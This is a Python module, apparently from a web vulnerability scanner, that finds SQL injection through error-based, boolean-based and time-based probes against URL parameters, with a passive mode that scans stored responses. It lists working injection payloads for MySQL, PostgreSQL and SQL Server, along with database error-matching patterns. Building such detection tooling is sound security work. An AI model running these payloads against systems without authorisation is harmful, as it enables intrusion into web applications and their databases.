from __future__ import annotations

import logging
import re
import time
import urllib.parse
from typing import Any

from framework.adapters.vuln_base import VulnTestAdapter, VulnTestResult

logger = logging.getLogger(__name__)

ERROR_PATTERNS: list[re.Pattern[str]] = [
    re.compile(r"SQL syntax.*MySQL", re.I),
    re.compile(r"Warning.*mysql_.*", re.I),
    re.compile(r"MySQLSyntaxErrorException", re.I),
    re.compile(r"valid MySQL result", re.I),
    re.compile(r"PostgreSQL.*ERROR", re.I),
    re.compile(r"Warning.*\Wpg_", re.I),
    re.compile(r"valid PostgreSQL result", re.I),
    re.compile(r"driver.*ORA[0-9]{5}", re.I),
    re.compile(r"ORA-[0-9]{5}", re.I),
    re.compile(r"Oracle.*Driver", re.I),
    re.compile(r"SQLite/JDBCDriver", re.I),
    re.compile(r"SQLite.Exception", re.I),
    re.compile(r"System.Data.SQLite", re.I),
    re.compile(r"Warning.*sqlite_.*", re.I),
    re.compile(r"valid SQLite", re.I),
    re.compile(r"SQLServer.*Driver", re.I),
    re.compile(r"com\.microsoft\.sqlserver", re.I),
    re.compile(r"Warning.*mssql_.*", re.I),
    re.compile(r"Driver.*SQL Server", re.I),
    re.compile(r"ODBC.*SQL Server", re.I),
    re.compile(r"Unclosed quotation mark", re.I),
    re.compile(r"Syntax error.*string", re.I),
]

BOOLEAN_TRUE_PAYLOADS = [
    "' OR '1'='1",
    "1' OR '1'='1",
    "1 OR 1=1",
    "1' OR 1=1 --",
    "1' OR '1'='1' --",
    '" OR "1"="1',
    "1\" OR \"1\"=\"1",
]

BOOLEAN_FALSE_PAYLOADS = [
    "' AND '1'='2",
    "1' AND '1'='2",
    "1 AND 1=2",
    "1' AND 1=2 --",
    "1' AND '1'='2' --",
    '" AND "1"="2',
    "1\" AND \"1\"=\"2",
]

TIME_BASED_PAYLOADS_MYSQL = [
    ("' OR SLEEP(3)--", 3),
    ("1' OR SLEEP(3)--", 3),
    ("' OR SLEEP(3)='", 3),
    ("1' OR SLEEP(3) AND '1'='1", 3),
]

TIME_BASED_PAYLOADS_PGSQL = [
    ("' OR (SELECT pg_sleep(3))--", 3),
    ("1' OR (SELECT pg_sleep(3))--", 3),
]

TIME_BASED_PAYLOADS_MSSQL = [
    ("' OR WAITFOR DELAY '0:0:3'--", 3),
    ("1' OR WAITFOR DELAY '0:0:3'--", 3),
]

TIME_BASED_PAYLOADS: list[tuple[str, int]] = (
    TIME_BASED_PAYLOADS_MYSQL + TIME_BASED_PAYLOADS_PGSQL + TIME_BASED_PAYLOADS_MSSQL
)


class SQLiAdapter(VulnTestAdapter):
    capability_id = "sqli_detection"
    tool_name = "sqli"
    description = "SQL Injection detection via error-based, boolean-based, and time-based techniques"

    def _run_tests(self, target: str, timeout: int = 120, **kwargs: Any) -> list[VulnTestResult]:
        results: list[VulnTestResult] = []
        params = self._get_params_dict(target)
        if not params:
            return results

        for param_name, param_value in params.items():
            logger.info("SQLi: testing parameter %s on %s", param_name, target)
            result = self._test_error_based(target, param_name, param_value)
            if result:
                results.append(result)
                continue
            result = self._test_boolean_based(target, param_name, param_value)
            if result:
                results.append(result)
                continue
            result = self._test_time_based(target, param_name, param_value, timeout)
            if result:
                results.append(result)

        return results

    def _run_passive_tests(self, target: str, artifacts: list[dict[str, Any]], timeout: int = 120) -> list[VulnTestResult]:
        results: list[VulnTestResult] = []
        for artifact in artifacts:
            body = artifact.get("response", "")
            if not body:
                continue
            
            for pattern in ERROR_PATTERNS:
                if pattern.search(body):
                    results.append(VulnTestResult(
                        vulnerable=True,
                        vulnerability_type="SQL Injection (Error-based)",
                        payload="N/A (Passive)",
                        parameter="unknown",
                        evidence=[{
                            "type": "error_pattern",
                            "pattern": pattern.pattern,
                            "body_snippet": body[:500],
                        }],
                        confidence=0.6,
                        severity="high",
                        request="Passive Analysis",
                        response=body[:2000],
                        status_code=artifact.get("status_code", 200),
                    ))
                    break
        return results

    def _extract_params(self, target: str) -> dict[str, str]:
        return super()._extract_params(target, fallback={"id": "1"})

    def _build_test_url(self, base_url: str, param_name: str, payload: str) -> str:
        parsed = urllib.parse.urlparse(base_url)
        new_query = urllib.parse.urlencode(
            {k: (payload if k == param_name else v) for k, v in self._extract_params(base_url).items()}
        )
        return f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{new_query}"

    def _test_error_based(self, target: str, param_name: str, param_value: str) -> VulnTestResult | None:
        error_payloads = [
            "'",
            '"',
            "\\",
            "' OR '1'='1",
            "' AND 1=convert(int,@@version)--",
            "' AND 1=CAST(1 AS INTEGER)--",
            "1' AND 1=CONVERT(int,@@version)--",
        ]
        baseline = self._simple_request(target)
        if baseline is None:
            return None

        for payload in error_payloads:
            test_url = self._build_test_url(target, param_name, payload)
            status, body, _ = self._make_request(test_url, timeout=self._timeout)
            if status == 0:
                continue
            for pattern in ERROR_PATTERNS:
                if pattern.search(body):
                    curl = self._build_curl_command(test_url)
                    return VulnTestResult(
                        vulnerable=True,
                        vulnerability_type="SQL Injection (Error-based)",
                        payload=payload,
                        parameter=param_name,
                        evidence=[{"type": "error_pattern", "pattern": pattern.pattern, "body_snippet": body[:500]}],
                        confidence=0.85,
                        severity="critical",
                        request=f"GET {test_url}",
                        response=body[:2000],
                        status_code=status,
                        curl_command=curl,
                    )
        return None

    def _test_boolean_based(self, target: str, param_name: str, param_value: str) -> VulnTestResult | None:
        true_url = self._build_test_url(target, param_name, BOOLEAN_TRUE_PAYLOADS[0])
        false_url = self._build_test_url(target, param_name, BOOLEAN_FALSE_PAYLOADS[0])

        true_ok, true_body, true_headers = self._make_request(true_url, timeout=self._timeout)
        if true_ok == 0:
            return None
        false_ok, false_body, false_headers = self._make_request(false_url, timeout=self._timeout)
        if false_ok == 0:
            return None

        true_len = len(true_body)
        false_len = len(false_body)

        if abs(true_len - false_len) > 50 or true_ok != false_ok:
            return VulnTestResult(
                vulnerable=True,
                vulnerability_type="SQL Injection (Boolean-based)",
                payload=BOOLEAN_TRUE_PAYLOADS[0],
                parameter=param_name,
                evidence=[{
                    "type": "boolean_diff",
                    "true_length": true_len,
                    "false_length": false_len,
                    "true_status": true_ok,
                    "false_status": false_ok,
                }],
                confidence=0.7,
                severity="critical",
                request=f"GET {true_url}\n\nGET {false_url}",
                response=f"TRUE ({true_ok}): {true_body[:200]}\nFALSE ({false_ok}): {false_body[:200]}",
                status_code=true_ok,
            )
        return None

    def _test_time_based(self, target: str, param_name: str, param_value: str, timeout: int) -> VulnTestResult | None:
        baseline_start = time.monotonic()
        baseline_url = self._build_test_url(target, param_name, param_value)
        self._make_request(baseline_url, timeout=self._timeout)
        baseline_time = time.monotonic() - baseline_start

        for payload, expected_delay in TIME_BASED_PAYLOADS:
            if expected_delay * 2 > timeout:
                continue
            test_url = self._build_test_url(target, param_name, payload)
            test_start = time.monotonic()
            self._make_request(test_url, timeout=self._timeout + expected_delay + 2)
            test_time = time.monotonic() - test_start

            if test_time > baseline_time + expected_delay * 0.7:
                curl = self._build_curl_command(test_url)
                return VulnTestResult(
                    vulnerable=True,
                    vulnerability_type="SQL Injection (Time-based)",
                    payload=payload,
                    parameter=param_name,
                    evidence=[{
                        "type": "time_diff",
                        "baseline_seconds": round(baseline_time, 3),
                        "test_seconds": round(test_time, 3),
                        "expected_delay": expected_delay,
                    }],
                    confidence=0.8,
                    severity="critical",
                    request=f"GET {test_url}",
                    response=f"Response time: {test_time:.3f}s (baseline: {baseline_time:.3f}s)",
                    status_code=200,
                    curl_command=curl,
                    duration_seconds=round(test_time, 3),
                )
        return None

    def _simple_request(self, target: str) -> tuple[int, str, dict[str, str]] | None:
        status, body, headers = self._make_request(target, timeout=self._timeout)
        if status == 0:
            return None
        return status, body, headers
